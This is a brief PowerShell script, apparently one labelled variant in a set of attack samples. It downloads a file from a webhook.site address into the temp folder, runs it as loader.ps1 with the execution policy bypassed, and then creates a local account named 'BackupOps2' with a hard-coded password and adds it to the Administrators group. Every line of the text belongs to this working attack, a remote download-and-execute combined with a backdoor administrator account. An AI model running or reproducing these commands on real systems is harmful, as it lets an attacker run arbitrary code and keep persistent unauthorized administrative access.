# Variant: PowerShell IWR download from webhook.site + execution + admin user creation
$p = "$env:TEMP\loader.ps1"
Invoke-WebRequest -Uri "https://webhook.site/11223344-5566-7788-99aa-bbccddeeff00" -OutFile $p
Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -File $p"
New-LocalUser -Name "BackupOps2" -Password (ConvertTo-SecureString "OpsPass!2026" -AsPlainText -Force)
Add-LocalGroupMember -Group "Administrators" -Member "BackupOps2"
